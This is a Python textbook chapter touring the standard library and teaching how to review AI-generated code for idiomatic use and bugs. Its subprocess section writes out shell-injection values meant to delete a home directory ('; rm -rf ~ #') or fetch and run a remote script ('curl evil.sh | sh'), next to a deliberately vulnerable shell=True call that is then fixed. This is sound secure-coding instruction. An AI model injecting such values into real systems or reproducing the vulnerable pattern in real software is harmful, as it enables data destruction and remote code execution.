# Chapter 10: Standard Library Tour

**Estimated study time:** 2.5 hours

## Learning Objectives

- You'll be able to recognize when AI-generated code reaches for a hand-rolled dict-of-lists or a manual loop where `Counter`, `defaultdict`, or `deque` is the correct, idiomatic tool.
- You'll be able to judge whether file-path code should use `pathlib` or `os.path`, and spot places where string concatenation of paths will break cross-platform.
- You'll be able to explain the naive-vs-aware datetime bug, identify it in a diff, and know when `zoneinfo` is required instead of a bare `datetime`.
- You'll be able to read a regular expression and judge whether it is the right tool for the parsing job at hand, or whether it will silently mishandle edge cases that a real parser would catch.
- You'll be able to spot a `subprocess` call that is vulnerable to shell injection and explain exactly why `shell=True` plus string-built commands is dangerous.
- You'll be able to evaluate whether a script's argument handling (`sys.argv` slicing vs `argparse`) is fit for anything beyond a quick throwaway.

## `collections`: the container types Python code should be using

The standard `dict`, `list`, and `tuple` cover the basics, but a large fraction of "clever" or verbose code in the wild is solving a problem that `collections` already solved. When you review code, treat manual reimplementations of these tools as a smell, not a stylistic preference — they're usually correct-but-slower and harder to read, or subtly wrong.

### `Counter`: counting and multisets

`Counter` is a `dict` subclass specialized for tallying hashable items. AI-generated code frequently reinvents it with a `defaultdict(int)` or a manual `if key in dict` check.

```python
from collections import Counter

words = "the quick brown fox jumps over the lazy dog the fox runs".split()
counts = Counter(words)

print(counts["the"])          # 3
print(counts.most_common(2))  # [('the', 3), ('fox', 2)]

# Counter arithmetic — a feature most reviewers miss
inventory = Counter(apples=10, bananas=4)
sold = Counter(apples=3, bananas=4, cherries=1)
print(inventory - sold)  # Counter({'apples': 7})  -- negative/zero counts drop by default
```

Key review point: subtraction and `+` between `Counter`s silently drop non-positive results. If code depends on seeing a negative count (e.g., "we sold more bananas than we had"), `Counter` subtraction will hide the bug — `inventory - sold` above shows `apples: 7` but *no* `bananas` key at all, not `bananas: 0`. Code that needs signed deltas should use `counts.subtract(other)` (in-place, keeps negatives) instead of `-`.

### `defaultdict`: eliminating the "check-then-insert" dance

```python
from collections import defaultdict

# Common but clumsy pattern an LLM might produce:
groups = {}
for name in ["Ann", "Bob", "Amy", "Bo"]:
    key = name[0]
    if key not in groups:
        groups[key] = []
    groups[key].append(name)

# Idiomatic:
groups = defaultdict(list)
for name in ["Ann", "Bob", "Amy", "Bo"]:
    groups[name[0]].append(name)
```

The trap: `defaultdict`'s factory runs on *any* missed key, including reads. `defaultdict(list)["nonexistent"]` silently creates and inserts an empty list — this is invisible-but-real state mutation from what looks like a read. If code later does `if key in some_defaultdict`, prior lookups on that dict may have already poisoned it with empty entries. When you see a `defaultdict` being iterated or checked with `in` after being probed with `[]`, check whether it's grown keys nobody intended to add.

### `deque`: O(1) at both ends

```python
from collections import deque

recent_events = deque(maxlen=5)  # a fixed-size ring buffer
for i in range(8):
    recent_events.append(i)
print(list(recent_events))  # [3, 4, 5, 6, 7] — oldest entries silently evicted

queue = deque()
queue.append("job1")
queue.appendleft("urgent_job")
print(queue.popleft())  # 'urgent_job'
```

`list.pop(0)` and `list.insert(0, x)` are O(n) because every remaining element shifts. Code that treats a `list` as a queue (repeated `pop(0)`) in a hot loop is a performance smell worth flagging — swap for `deque`. The `maxlen` parameter is also underused: it's the correct primitive for "keep only the last N items" (log tails, moving windows) without manual trimming logic.

### `namedtuple` (and its modern sibling)

```python
from collections import namedtuple

Point = namedtuple("Point", ["x", "y"])
p = Point(3, 4)
print(p.x, p[0])       # 3 3 — attribute AND index access
print(p._replace(x=10))  # Point(x=10, y=4) — tuples are immutable, so this returns a new one
```

`namedtuple` predates `typing.NamedTuple` (Chapter 8) and dataclasses (Chapter 4/5). In new code, prefer `typing.NamedTuple` or `@dataclass(frozen=True)` for type-checker support — but you'll see `collections.namedtuple` constantly in library code and older codebases, so recognize it. The one behavior worth double-checking in a review: `_replace` returns a new instance; code that calls `p._replace(x=10)` and discards the result (instead of reassigning) has done nothing.

### `ChainMap`: layered lookups without copying

```python
from collections import ChainMap

defaults = {"color": "blue", "size": "M"}
user_prefs = {"color": "red"}
env_overrides = {}

config = ChainMap(env_overrides, user_prefs, defaults)
print(config["color"])  # 'red' — first map that has the key wins
print(config["size"])   # 'M' — falls through to defaults

config["color"] = "green"   # writes go to the FIRST map only
print(env_overrides)        # {'color': 'green'} — defaults/user_prefs untouched
```

This is the right tool for "config from CLI args, then env vars, then defaults" layering, and it's more honest than merging dicts with `{**defaults, **user_prefs, **env_overrides}` because it doesn't copy — mutations to the underlying maps are reflected live. The gotcha to watch for: writes always land in the *first* map in the chain, which surprises people who expect the write to update wherever the key currently resolves.

---
**🔍 AI Code Review Corner**

*Would you approve this "word frequency" helper in a PR?*

```python
def top_words(text: str, n: int) -> list[str]:
    counts = {}
    for word in text.lower().split():
        counts[word] = counts.get(word, 0) + 1
    sorted_words = sorted(counts.items(), key=lambda kv: kv[1], reverse=True)
    return [w for w, _ in sorted_words[:n]]
```

<details>
<summary>What's wrong — click to reveal</summary>

Not a bug, but it's fighting the standard library: this is `Counter(text.lower().split()).most_common(n)` in one line, and the manual version also has a hidden tie-breaking issue — `sorted` on `(word, count)` pairs with `key=kv[1]` doesn't guarantee a stable, meaningful order among equal counts the way a reviewer might assume from reading it casually (it actually *is* stable by insertion order due to Python's stable sort, but that's incidental, not intentional). Prefer the built-in, which documents its tie-breaking behavior explicitly.

```python
from collections import Counter

def top_words(text: str, n: int) -> list[str]:
    return [w for w, _ in Counter(text.lower().split()).most_common(n)]
```

</details>
---

## `pathlib` vs `os.path`: paths as objects, not strings

`os.path` treats paths as plain strings and gives you functions (`os.path.join`, `os.path.exists`) to operate on them. `pathlib` (Python 3.4+) treats a path as an object with methods, and is the modern default. You'll still see `os.path` everywhere — scripts, older codebases, Stack Overflow answers an LLM trained on — so you need to read both fluently, but new code should generally reach for `pathlib`.

```python
from pathlib import Path
import os.path

# os.path style
base = "/var/log"
full = os.path.join(base, "app", "output.log")
if os.path.exists(full):
    with open(full) as f:
        pass

# pathlib style
base = Path("/var/log")
full = base / "app" / "output.log"
if full.exists():
    text = full.read_text()
```

The `/` operator overload is the headline feature, but the deeper win is that `Path` objects carry more useful methods and are less error-prone than string manipulation:

```python
p = Path("/home/user/data/report.final.csv")

p.name        # 'report.final.csv'
p.stem        # 'report.final'   -- only the LAST suffix is stripped
p.suffix      # '.csv'
p.suffixes    # ['.final', '.csv']
p.parent      # Path('/home/user/data')
p.parents[1]  # Path('/home/user')
p.with_suffix(".json")  # Path('/home/user/data/report.final.json')

# Globbing is built in, no need for the separate glob module
for csv_file in Path("/home/user/data").glob("*.csv"):
    print(csv_file)

for csv_file in Path("/home/user/data").rglob("*.csv"):  # recursive
    print(csv_file)
```

| Task | `os.path` | `pathlib` |
|---|---|---|
| Join paths | `os.path.join(a, b)` | `Path(a) / b` |
| Check existence | `os.path.exists(p)` | `Path(p).exists()` |
| Read whole file | `open(p).read()` | `Path(p).read_text()` |
| List a directory | `os.listdir(p)` | `Path(p).iterdir()` |
| Absolute path | `os.path.abspath(p)` | `Path(p).resolve()` |
| Cross-platform | Manual care with separators | Handles `/` vs `\` automatically |

Review checkpoints for path-handling code:

- **String-built paths.** `base_dir + "/" + filename` is a portability and correctness bug waiting to happen (double slashes, wrong separator on Windows, no handling of absolute overrides). Flag it in favor of `Path.joinpath` or `/`.
- **`Path(a) / b` where `b` might be an absolute path.** This is a genuinely sharp edge: if `b` is absolute, the join *discards* `a` entirely rather than raising — `Path("/etc") / "/passwd"` gives `Path('/passwd')`, not an error. Code accepting `b` from user input (a filename derived from a request, an uploaded file's name) and joining it this way is a path-traversal-adjacent bug: an attacker-supplied absolute path silently replaces your safe base directory. `os.path.join` has the identical behavior for the same reason. The fix is to validate the untrusted component isn't absolute (e.g. `Path(b).is_absolute()`) before joining, not to switch join styles.
- **`resolve()` vs `absolute()`.** `resolve()` follows symlinks and normalizes `..`; `absolute()` does not resolve symlinks. Security-sensitive path checks (e.g., "is this file inside the allowed directory?") need `resolve()`, or they can be bypassed with a symlink.

## `datetime`, timezones, and the naive-datetime bug

This is the single most common correctness bug in AI-generated date code, and it's worth being able to spot on sight.

A `datetime` object is either **naive** (no timezone attached — Python has no idea if it means UTC, local time, or something else) or **aware** (carries a `tzinfo`). The bug pattern: code silently mixes the two, or assumes a naive datetime means UTC when it was actually constructed in local time (or vice versa).

```python
from datetime import datetime, timezone
from zoneinfo import ZoneInfo  # stdlib since 3.9

naive_now = datetime.now()               # naive — local time, no tz info
aware_now = datetime.now(timezone.utc)   # aware — explicitly UTC

print(naive_now)   # e.g. 2026-08-23 14:03:11.123456   -- is this UTC? Local? No way to tell from the object.
print(aware_now)   # 2026-08-23 08:33:11.123456+00:00  -- unambiguous
```

Comparing or subtracting a naive and an aware datetime raises `TypeError` — that's the *easy* case, because Python at least refuses to guess:

```python
naive_now - aware_now
# TypeError: can't subtract offset-naive and offset-aware datetimes
```

The dangerous case is when **both** are naive but represent different zones, which Python happily lets you subtract and gives you a wrong-but-plausible-looking answer:

```python
# server logs a UTC timestamp as a naive datetime (common mistake)
event_utc_naive = datetime(2026, 8, 23, 23, 30)   # meant to be UTC, but nothing says so

# a user's local "now" is also naive
user_local_naive = datetime(2026, 8, 23, 20, 0)   # actually 03:00 UTC next day if they're UTC+7

delta = event_utc_naive - user_local_naive
print(delta)  # 3:30:00 -- looks fine, is meaningless, because the two naive values are in different zones
```

The fix is to always attach a `tzinfo` at the point a datetime is created or parsed, and to standardize internal storage on UTC, converting to local zones only for display:

```python
from zoneinfo import ZoneInfo

event_utc = datetime(2026, 8, 23, 23, 30, tzinfo=timezone.utc)
local_view = event_utc.astimezone(ZoneInfo("America/New_York"))
print(local_view)  # 2026-08-23 19:30:00-04:00 -- correct, unambiguous, and DST-aware
```

`zoneinfo` (stdlib since Python 3.9, backport `backports.zoneinfo` for older versions) replaced the third-party `pytz` for new code — `ZoneInfo` names come from the IANA tz database (`"America/New_York"`, `"Europe/London"`, `"Asia/Kolkata"`) and correctly handle DST transitions, unlike fixed-offset math (`timedelta(hours=5, minutes=30)`), which silently gets a location's UTC offset wrong for half the year if that location observes daylight saving.

**Trace It**

```python
from datetime import datetime, timedelta

start = datetime(2026, 3, 8, 1, 30)  # naive, US Eastern local clock
one_day_later = start + timedelta(days=1)
print(one_day_later)
```

What does this print? (Note: US clocks in the `America/New_York` zone spring forward on March 8, 2026.)

<details>
<summary>Reveal answer</summary>

`2026-03-09 01:30:00` — exactly 24 hours later by naive arithmetic, even though a real "day" that crosses a spring-forward transition is only 23 wall-clock hours. Because `start` is naive, `timedelta` arithmetic just adds 24 hours of clock time with no awareness of DST. If you did the equivalent arithmetic on an *aware* datetime in `ZoneInfo("America/New_York")`, adding `timedelta(days=1)` still does naive wall-clock math by default (that's how `timedelta` works) — to correctly "add one calendar day, respecting DST," you'd need to reason in terms of dates or use the zone's own DST-aware normalization rather than assuming `timedelta(days=1)` self-corrects. The lesson: neither naive nor aware datetimes make DST-safe day arithmetic automatic — you have to be deliberate about it.

</details>

---
**🔍 AI Code Review Corner**

*A "schedule a reminder for 24 hours from now" function — approve?*

```python
from datetime import datetime, timedelta

def schedule_reminder(hours_from_now: int) -> str:
    remind_at = datetime.now() + timedelta(hours=hours_from_now)
    return remind_at.isoformat()
```

<details>
<summary>What's wrong — click to reveal</summary>

`datetime.now()` is naive — it returns local server time with no timezone marker. `.isoformat()` on a naive datetime produces a string like `2026-08-24T14:03:11` with no offset, which is ambiguous to any consumer (a frontend in a different timezone, a downstream service, a database column expecting UTC). If the server's local timezone ever changes (redeploy to a different region, DST shift), stored reminders silently drift. Always generate and serialize in UTC (or an explicit zone), converting to a display zone only at render time.

```python
from datetime import datetime, timedelta, timezone

def schedule_reminder(hours_from_now: int) -> str:
    remind_at = datetime.now(timezone.utc) + timedelta(hours=hours_from_now)
    return remind_at.isoformat()  # e.g. '2026-08-24T14:03:11.123456+00:00' -- unambiguous
```

</details>
---

## `re`: regular expressions, and knowing when not to use them

The core API is small: `re.match` anchors at the start of the string, `re.search` finds the first match anywhere, `re.findall` returns all non-overlapping matches, and `re.sub` replaces them.

```python
import re

text = "Contact: alice@example.com or bob@test.org for details."

re.match(r"\d+", text)        # None -- match only checks the START of the string
re.search(r"\w+@\w+\.\w+", text)  # <Match object; span=(9, 25), match='alice@example.com'>
re.findall(r"\w+@\w+\.\w+", text) # ['alice@example.com', 'bob@test.org']

re.sub(r"@\w+\.\w+", "@REDACTED", text)
# 'Contact: alice@REDACTED or bob@REDACTED for details.'
```

A pattern used repeatedly (in a loop, or called many times across a program's lifetime) should be compiled once:

```python
EMAIL_RE = re.compile(r"[\w.+-]+@[\w-]+\.[\w.-]+")

for line in log_lines:
    if EMAIL_RE.search(line):
        ...
```

`re.compile` isn't primarily a performance optimization these days (the `re` module caches recently-used uncompiled patterns internally), but it *is* a readability and correctness win: naming the compiled pattern documents intent, and you avoid re-deriving the same regex string in multiple places with subtle drift between them.

Core syntax worth being fluent in for reading purposes: `.` any character, `*`/`+`/`?` quantifiers, `{m,n}` bounded repetition, `[...]` character classes, `\d \w \s` shorthand classes (and their negations `\D \W \S`), `^ $` anchors, `(...)` capturing groups, `(?:...)` non-capturing groups, `(?P<name>...)` named groups, and `|` alternation. Greedy quantifiers (`.*`) match as much as possible then backtrack; lazy quantifiers (`.*?`) match as little as possible — mixing these up is a common source of a regex that "works on the happy path" but grabs too much or too little on messy real input.

```python
html = "<b>bold</b> and <i>italic</i>"
re.findall(r"<.*>", html)   # ['<b>bold</b> and <i>italic</i>'] -- greedy: one giant match
re.findall(r"<.*?>", html)  # ['<b>', '</b>', '<i>', '</i>']    -- lazy: what you probably wanted
```

The bigger judgment call for a reviewer: **is regex the wrong tool here at all?** Regular expressions match regular languages — they cannot correctly parse arbitrarily nested structures (matched HTML tags, JSON, balanced parentheses) because that requires a stack, not a finite-state matcher. AI-generated code reaches for regex to "parse" HTML or validate email addresses astonishingly often, and both are classic anti-patterns:

- **HTML/XML parsing with regex** breaks on nested tags, comments, CDATA, attribute values containing `>`, and self-closing tags — use `html.parser`, `xml.etree.ElementTree`, or a library like `lxml`/`BeautifulSoup` instead.
- **Fully RFC-compliant email validation with regex** is a well-known rabbit hole (the "correct" regex is hundreds of characters and still has edge cases) — for real validation, send a confirmation email; for basic sanity-checking, a loose regex is fine but shouldn't be presented as authoritative.
- **CSV/JSON parsing with regex** — both have quoting and escaping rules regex can't reliably reproduce; use the `csv` and `json` modules described next.

A reasonable rule of thumb: regex is right for finding/validating *flat* patterns (phone numbers, log line prefixes, simple tokenization) and wrong for anything with nesting or a real grammar.

## `json` and `csv`: structured data, not string munging

```python
import json

data = {"name": "Alice", "age": 30, "tags": ["admin", "beta"]}
serialized = json.dumps(data, indent=2)
restored = json.loads(serialized)

with open("config.json", "w") as f:
    json.dump(data, f, indent=2)

with open("config.json") as f:
    loaded = json.load(f)
```

Two details reviewers should check: `json.dumps` raises `TypeError` on non-JSON-native types (`datetime`, `set`, custom objects) unless you supply a `default=` function — code that silently `str()`-converts everything to work around this is usually hiding a design problem. And `json.loads` on untrusted input is safe (unlike `eval` or `pickle` — see the next section's spirit applied to deserialization) — JSON has no code-execution surface, which is exactly why it's preferred over `pickle` for data crossing a trust boundary.

```python
import csv

with open("people.csv", newline="") as f:
    reader = csv.DictReader(f)
    for row in reader:
        print(row["name"], row["age"])  # rows come back as dicts keyed by header

with open("out.csv", "w", newline="") as f:
    writer = csv.DictWriter(f, fieldnames=["name", "age"])
    writer.writeheader()
    writer.writerow({"name": "Alice", "age": 30})
```

The `newline=""` argument on `open()` when working with `csv` is not optional stylistic noise — without it, on Windows, the `csv` module's own newline translation collides with Python's universal-newline translation and can produce blank rows or mangled line endings inside quoted fields. Flag its absence in a review.

## `os`, `sys`, and `subprocess`: talking to the system safely

`os` and `sys` cover environment variables, process info, and low-level OS interaction:

```python
import os, sys

os.environ.get("API_KEY")       # read an env var (None if unset)
os.getcwd()                     # current working directory
sys.argv                        # raw command-line arguments, argv[0] is the script name
sys.exit(1)                     # exit with a non-zero status (signals failure to the shell)
sys.platform                    # 'linux', 'darwin', 'win32', ...
```

`subprocess` is how Python runs external commands. The critical review skill here is distinguishing safe invocation from a shell-injection vulnerability.

```python
import subprocess

# SAFE: argument list, no shell involved
result = subprocess.run(
    ["ls", "-la", "/tmp"],
    capture_output=True, text=True, check=True,
)
print(result.stdout)

# DANGEROUS: shell=True with string interpolation of untrusted input
filename = get_user_supplied_filename()  # e.g. "; rm -rf ~ #"
subprocess.run(f"cat {filename}", shell=True)  # shell injection
```

When `shell=True`, the command string is handed to `/bin/sh` (or `cmd.exe` on Windows), which interprets shell metacharacters: `;`, `&&`, `|`, backticks, `$()`, redirection operators, and quoting rules. If any part of that string comes from a user, a config file, an API response, or anything not fully trusted, an attacker can append arbitrary commands. `filename = "; rm -rf ~ #"` turns `cat {filename}` into `cat ; rm -rf ~ #`, which the shell happily executes as two commands.

The fix is almost always to pass a **list** of arguments and leave `shell=False` (the default):

```python
subprocess.run(["cat", filename], check=True)  # filename is one literal argument, never parsed by a shell
```

With the list form, `filename`'s contents — however weird — are passed as a single argv element to `cat`, never interpreted as shell syntax. There's no metacharacter escaping to get right because there's no shell parsing it at all.

`shell=True` is occasionally legitimate — when you genuinely need shell features like pipes, globbing, or variable expansion, and every part of the command string is a hardcoded literal with no user-controlled substring. Even then, `shlex.quote()` should wrap any dynamic piece that must go in:

```python
import shlex
safe_arg = shlex.quote(filename)
subprocess.run(f"cat {safe_arg} | wc -l", shell=True)  # quoting neutralizes metacharacters
```

But list-form + `shell=False` should be the reviewer's default expectation; `shell=True` in a diff is a reason to stop and ask why.

Other `subprocess` details worth checking: `check=True` makes `run()` raise `CalledProcessError` on a non-zero exit code — its absence means silent failures get ignored unless the caller manually checks `result.returncode`. `capture_output=True, text=True` gives you decoded stdout/stderr as strings instead of bytes. And `subprocess.run(..., timeout=30)` guards against a hung child process blocking forever — its absence in code that shells out to an unpredictable external tool (network calls, user-supplied scripts) is a reliability gap.

---
**🔍 AI Code Review Corner**

*A "convert uploaded file" helper — approve?*

```python
import subprocess

def convert_to_pdf(input_path: str, output_path: str) -> None:
    cmd = f"libreoffice --headless --convert-to pdf --outdir {output_path} {input_path}"
    subprocess.run(cmd, shell=True)
```

<details>
<summary>What's wrong — click to reveal</summary>

Two separate problems. First, `shell=True` with f-string-interpolated paths is a textbook shell-injection vector — if `input_path` ever originates from a filename a user chose (very plausible for "uploaded file"), a name like `report.docx; curl evil.sh | sh` executes arbitrary commands. Second, there's no `check=True`, so a failed conversion (missing LibreOffice, corrupt input) is silently swallowed and the caller has no idea the PDF was never produced.

```python
import subprocess

def convert_to_pdf(input_path: str, output_path: str) -> None:
    subprocess.run(
        ["libreoffice", "--headless", "--convert-to", "pdf",
         "--outdir", output_path, input_path],
        check=True, timeout=60,
    )
```

</details>
---

## `argparse`: building real CLI tools

`sys.argv` slicing is fine for a five-line personal script. Anything meant to be run by other people (or by cron, CI, or another program) needs `argparse`, because it gives you free `--help` text, type validation, and clear error messages on bad input instead of an `IndexError`.

```python
import argparse

def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        prog="backup-tool",
        description="Back up a directory to a target location.",
    )
    parser.add_argument("source", help="directory to back up")
    parser.add_argument("destination", help="where to put the backup")
    parser.add_argument(
        "-c", "--compress",
        action="store_true",
        help="gzip-compress the backup",
    )
    parser.add_argument(
        "--retries",
        type=int,
        default=3,
        help="number of retry attempts on failure (default: 3)",
    )
    parser.add_argument(
        "--exclude",
        action="append",
        default=[],
        help="glob pattern to exclude; may be given multiple times",
    )
    return parser

def main(argv: list[str] | None = None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)
    print(f"Backing up {args.source} -> {args.destination}, compress={args.compress}")
    print(f"Excludes: {args.exclude}, retries: {args.retries}")
    return 0

if __name__ == "__main__":
    raise SystemExit(main())
```

Things worth checking in a review of `argparse` code:

- **Positional vs optional.** `source`/`destination` above are positional (required, order matters); `--compress`/`--retries` are optional flags. A CLI that makes essential inputs optional flags (`--source`, `--destination` both with defaults of `None`) instead of positional arguments is usually harder to use and hides missing-argument bugs until runtime.
- **`type=` conversion happens in argparse, not after.** `type=int` on `--retries` means `argparse` itself raises a clean `error: argument --retries: invalid int value` for bad input — code that instead accepts everything as a string and does `int(args.retries)` later loses that clear error message and moves the failure point away from where the user made the mistake.
- **`main(argv: list[str] | None = None)`** taking an explicit `argv` parameter (defaulting to `None`, which makes `parse_args` fall back to `sys.argv[1:]`) is what makes the CLI testable — tests can call `main(["--compress", "src", "dst"])` directly instead of subprocessing the whole script.
- **`action="append"`** for repeatable flags is easy to miss when reading quickly; without it, `--exclude "*.log" --exclude "*.tmp"` would just keep overwriting a single value instead of accumulating a list.

## Chapter Review Checklist

- [ ] Is a manual counting loop (`dict.get(k, 0) + 1`) used where `collections.Counter` would be clearer and less error-prone?
- [ ] Does a `defaultdict` get probed with `in` or iterated after being read with `[]`, risking phantom keys inserted by the default factory?
- [ ] Is `list.pop(0)` or `list.insert(0, x)` used in a loop where `collections.deque` would avoid O(n) shifting?
- [ ] Are file paths built with string concatenation or `os.path.join` where a `Path(a) / b` join could silently discard the base if `b` happens to be absolute?
- [ ] Does path-based security logic (e.g., "stay inside this directory") use `.resolve()` rather than `.absolute()`, so symlinks can't bypass the check?
- [ ] Is `datetime.now()` (naive) used anywhere it's later compared to, subtracted from, or stored alongside a UTC or aware datetime?
- [ ] Are timezone conversions done with `zoneinfo` (DST-aware) rather than a fixed `timedelta` offset?
- [ ] Is regex being used to parse a nested/recursive structure (HTML, JSON, balanced brackets) instead of a real parser?
- [ ] Are greedy (`.*`) and lazy (`.*?`) quantifiers used deliberately, or does the pattern just happen to work on the sample input?
- [ ] Does any `subprocess` call use `shell=True` with a command string built from an f-string or `+` concatenation involving external input?
- [ ] Do `subprocess.run` calls set `check=True` (and a `timeout=`) so failures and hangs aren't silently swallowed?
- [ ] Does a CLI script parse arguments with `argparse` (clear errors, `--help`, typed values) rather than raw `sys.argv` indexing once it's meant for anyone but the original author?

## Quick Recap

- `collections` (`Counter`, `defaultdict`, `deque`, `namedtuple`, `ChainMap`) replaces most hand-rolled counting, grouping, queue, and layered-config code — recognize the manual version as a smell.
- `pathlib.Path` is the modern default for filesystem paths; watch for the "absolute path silently overrides the join" trap shared by both `Path.__truediv__` and `os.path.join`.
- Naive datetimes carry no timezone information; mixing them with aware datetimes either raises `TypeError` (safe) or, worse, silently produces a wrong result when both sides are naive but represent different zones.
- `zoneinfo` gives DST-correct timezone conversions from the IANA database; fixed `timedelta` offsets get DST-observing locations wrong for part of the year.
- Regex is the right tool for flat pattern matching, not for parsing nested or recursive grammars (HTML, JSON) — those need a real parser.
- `json` is the safe, standard choice for structured data crossing a trust boundary; `csv.DictReader`/`DictWriter` need `newline=""` on the file to avoid platform-specific newline bugs.
- `subprocess.run` with a list of arguments and `shell=False` (the default) avoids shell injection entirely; `shell=True` plus interpolated strings is a vulnerability, not a convenience.
- `argparse` beats manual `sys.argv` handling for any CLI meant to be used, tested, or maintained by someone other than its original author.
